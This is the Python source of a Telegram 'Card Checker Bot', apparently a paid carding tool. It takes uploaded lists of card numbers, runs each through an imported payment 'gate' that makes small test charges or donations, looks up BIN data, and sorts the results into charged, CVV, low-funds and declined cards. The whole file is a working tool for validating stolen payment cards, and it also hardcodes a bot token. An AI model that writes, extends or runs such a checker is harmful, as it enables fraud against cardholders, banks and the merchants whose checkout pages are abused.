import requests
import telebot, time
from telebot import types
from gate import Tele
import os

token = '8740079730:AAFwm_3mjhbk_5FcxXXV4j6-uwXKyfWigrw'
bot = telebot.TeleBot(token, parse_mode="HTML")

# ============== SUCCESS MESSAGES FROM 4 GATES ==============
SUCCESS_MESSAGES = [
    "Payment Successful!",          # Gate 1
    "Donation Successful!",         # Gate 2
    "Donation Successful!",         # Gate 3
    "Donation Successful!"          # Gate 4
]

def is_success_response(response_text):
    """Check if response contains any success message"""
    for msg in SUCCESS_MESSAGES:
        if msg in response_text:
            return True
    return False

# ============== START COMMAND ==============
@bot.message_handler(commands=["start"])
def start(message):
    if not str(message.chat.id) == '6931544887':
        bot.reply_to(
            message, 
            "🚫 <b>Access Denied</b>\n\n"
            "You cannot use this bot. Contact developers to purchase a bot subscription:\n"
            "👉 @minkhant8792"
        )
        return
    
    welcome_msg = """
✨ <b>Welcome to Card Checker Bot</b> ✨

📁 <i>Please send a combo.txt file to begin checking.</i>

━━━━━━━━━━━━━━━━━━
<b>Bot Features:</b>
• Fast card checking
• Bin information lookup
• Real-time statistics
• Stop function anytime
━━━━━━━━━━━━━━━━━━

<i>Developed by:</i> @minkhant8792
    """
    bot.reply_to(message, welcome_msg)

# ============== DOCUMENT HANDLER ==============
@bot.message_handler(content_types=["document"])
def main(message):
    if not str(message.chat.id) == '6931544887':
        bot.reply_to(
            message,
            "🔒 <b>Restricted Access</b>\n\n"
            "This bot is private. For subscription inquiries:\n"
            "📞 @minkhant8792"
        )
        return
    
    stats = {
        'dd': 0,      # Declined
        'live': 0,    # Live
        'ch': 0,      # Charged
        'ccn': 0,     # CCN
        'cvv': 0,     # CVV
        'lowfund': 0, # Low funds
        'total': 0    # Total cards
    }
    
    processing_msg = bot.reply_to(
        message,
        "🔄 <b>Processing Started</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "📁 <i>Downloading file...</i>\n"
        "⏳ <i>Please wait while we process your cards.</i>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "👨‍💻 <i>Developer:</i> @minkhant8792"
    )
    ko = processing_msg.message_id
    
    ee = bot.download_file(bot.get_file(message.document.file_id).file_path)
    with open("combo.txt", "wb") as w:
        w.write(ee)
    
    try:
        with open("combo.txt", 'r') as file:
            lino = file.readlines()
            stats['total'] = len(lino)
            
            for cc in lino:
                cc = cc.strip()
                if not cc:
                    continue
                
                # Check for stop file
                current_dir = os.getcwd()
                for filename in os.listdir(current_dir):
                    if filename.endswith(".stop"):
                        bot.edit_message_text(
                            chat_id=message.chat.id,
                            message_id=ko,
                            text="🛑 <b>Process Stopped</b>\n\n"
                                 "━━━━━━━━━━━━━━━━━━\n"
                                 "✅ Successfully stopped checking.\n"
                                 "📊 Results saved in memory.\n"
                                 "━━━━━━━━━━━━━━━━━━\n"
                                 "💻 <i>Bot by:</i> @minkhant8792"
                        )
                        if os.path.exists('stop.stop'):
                            os.remove('stop.stop')
                        return
                
                # Get bin information
                bin_info = {
                    'brand': 'Unknown',
                    'type': 'Unknown',
                    'country_name': 'Unknown',
                    'country_flag': '🏳️',
                    'bank': 'Unknown'
                }
                
                try:
                    data = requests.get(f'https://bins.antipublic.cc/bins/{cc[:6]}', timeout=5).json()
                    bin_info['brand'] = data.get('brand', 'Unknown')
                    bin_info['type'] = data.get('type', 'Unknown')
                    bin_info['country_name'] = data.get('country_name', 'Unknown')
                    bin_info['country_flag'] = data.get('country_flag', '🏳️')
                    bin_info['bank'] = data.get('bank', 'Unknown')
                except:
                    pass
                
                start_time = time.time()
                try:
                    last = str(Tele(cc))
                except Exception as e:
                    print(f"Error processing card: {e}")
                    last = 'missing payment form'
                
                end_time = time.time()
                execution_time = end_time - start_time
                
                # Create inline keyboard
                mes = types.InlineKeyboardMarkup(row_width=2)
                
                card_btn = types.InlineKeyboardButton(
                    f"💳 {cc[:6]}••••••{cc[-4:] if len(cc) > 10 else cc}",
                    callback_data='card_info'
                )
                
                status_text = "✅ CHARGED" if is_success_response(last) else \
                              "🔴 DECLINED" if 'declined' in last.lower() else \
                              "⚠️  REVIEW" if 'security code' in last else \
                              "💰 LOW FUND" if 'insufficient funds' in last else \
                              "🔐 3DS" if 'additional action' in last else "🔄 PROCESSING"
                
                status_btn = types.InlineKeyboardButton(
                    f"📊 STATUS: {status_text}",
                    callback_data='status_info'
                )
                
                stats_btns = []
                stats_btns.append(types.InlineKeyboardButton(f"✅ {stats['ch']}", callback_data='charged'))
                stats_btns.append(types.InlineKeyboardButton(f"🔴 {stats['dd']}", callback_data='declined'))
                stats_btns.append(types.InlineKeyboardButton(f"🔐 {stats['ccn']}", callback_data='ccn'))
                stats_btns.append(types.InlineKeyboardButton(f"⚠️ {stats['cvv']}", callback_data='cvv'))
                stats_btns.append(types.InlineKeyboardButton(f"💰 {stats['lowfund']}", callback_data='lowfund'))
                stats_btns.append(types.InlineKeyboardButton(f"📊 {stats['total']}", callback_data='total'))
                
                processed = stats['ch'] + stats['dd'] + stats['ccn'] + stats['cvv'] + stats['lowfund']
                progress_percent = (processed / stats['total'] * 100) if stats['total'] > 0 else 0
                progress_bar = "█" * int(progress_percent / 10) + "░" * (10 - int(progress_percent / 10))
                progress_btn = types.InlineKeyboardButton(f"📈 {progress_bar} {progress_percent:.1f}%", callback_data='progress')
                stop_btn = types.InlineKeyboardButton("🛑 STOP", callback_data='stop')
                
                mes.row(card_btn)
                mes.row(status_btn)
                mes.row(*stats_btns[:3])
                mes.row(*stats_btns[3:])
                mes.row(progress_btn)
                mes.row(stop_btn)
                
                bot.edit_message_text(
                    chat_id=message.chat.id,
                    message_id=ko,
                    text=f"""
🔄 <b>Processing Cards</b>
━━━━━━━━━━━━━━━━━━
📁 <b>Current Card:</b> <code>{cc}</code>
⏱️ <b>Time:</b> {execution_time:.2f}s
📊 <b>Progress:</b> {processed}/{stats['total']}
━━━━━━━━━━━━━━━━━━
<i>Processing in real-time...</i>
━━━━━━━━━━━━━━━━━━
👨‍💻 <i>Developer:</i> @minkhant8792
                    """,
                    reply_markup=mes
                )
                
                msg_template = f"""
💳 <b>Card Check Result</b>
━━━━━━━━━━━━━━━━━━
<b>Card:</b> <code>{cc}</code>
<b>Response:</b> {{response}}

<b>Bin Info:</b> <code>{cc[:6]}</code> • {bin_info['type']} • {bin_info['brand']}
<b>Bank:</b> {bin_info['bank']}
<b>Country:</b> {bin_info['country_flag']} {bin_info['country_name']}

⏱️ <b>Time:</b> {execution_time:.2f}s
━━━━━━━━━━━━━━━━━━
👨‍💻 <i>Bot by:</i> @strawhatchannel96
                """
                
                # ========== RESPONSE HANDLING WITH ALL 4 SUCCESS MESSAGES ==========
                if is_success_response(last):
                    stats['ch'] += 1
                    bot.reply_to(
                        message,
                        msg_template.format(response="✅ $0.50 Charged Successfully")
                    )
                    
                elif 'Your card does not support this type of purchase' in last:
                    stats['cvv'] += 1
                    
                elif 'security code is incorrect' in last or 'security code is invalid' in last:
                    stats['ccn'] += 1
                    
                elif 'insufficient funds' in last:
                    stats['lowfund'] += 1
                    bot.reply_to(
                        message,
                        msg_template.format(response="💰 Insufficient Funds")
                    )
                    
                elif 'The payment needs additional action before completion!' in last:
                    stats['cvv'] += 1
                    bot.reply_to(
                        message,
                        msg_template.format(response="🔐 3DS Verification Required")
                    )
                    
                else:
                    stats['dd'] += 1
                    time.sleep(6)
    
    except Exception as e:
        print(f"Error: {e}")
        bot.edit_message_text(
            chat_id=message.chat.id,
            message_id=ko,
            text=f"❌ <b>Error Occurred</b>\n\n━━━━━━━━━━━━━━━━━━\n<i>Error details:</i> {str(e)[:100]}\n━━━━━━━━━━━━━━━━━━\n👨‍💻 <i>Contact:</i> @minkhant8792"
        )
        return
    
    bot.edit_message_text(
        chat_id=message.chat.id,
        message_id=ko,
        text=f"""
✅ <b>Processing Complete</b>
━━━━━━━━━━━━━━━━━━
📊 <b>Final Results:</b>
• ✅ Charged: {stats['ch']}
• 🔴 Declined: {stats['dd']}
• 🔐 CCN: {stats['ccn']}
• ⚠️ CVV: {stats['cvv']}
• 💰 Low Funds: {stats['lowfund']}
━━━━━━━━━━━━━━━━━━
📁 <b>Total Cards:</b> {stats['total']}
⏱️ <b>Process completed successfully</b>
━━━━━━━━━━━━━━━━━━
👨‍💻 <i>Bot by:</i> @minkhant8792
        """
    )

# ============== STOP CALLBACK ==============
@bot.callback_query_handler(func=lambda call: call.data == 'stop')
def menu_callback(call):
    bot.answer_callback_query(call.id, "🛑 Stopping process...")
    with open("stop.stop", "w") as file:
        file.write("Stopped by user")
    bot.edit_message_text(
        chat_id=call.message.chat.id,
        message_id=call.message.message_id,
        text="🛑 <b>Stop Request Received</b>\n\n━━━━━━━━━━━━━━━━━━\n⏳ <i>Stopping process on next card...</i>\n━━━━━━━━━━━━━━━━━━\n👨‍💻 <i>Bot by:</i> @minkhant8792"
    )

# ============== START POLLING ==============
if __name__ == "__main__":
    print("✨ Bot starting with enhanced UI...")
    print("👨‍💻 Developer: @minkhant8792")
    bot.polling()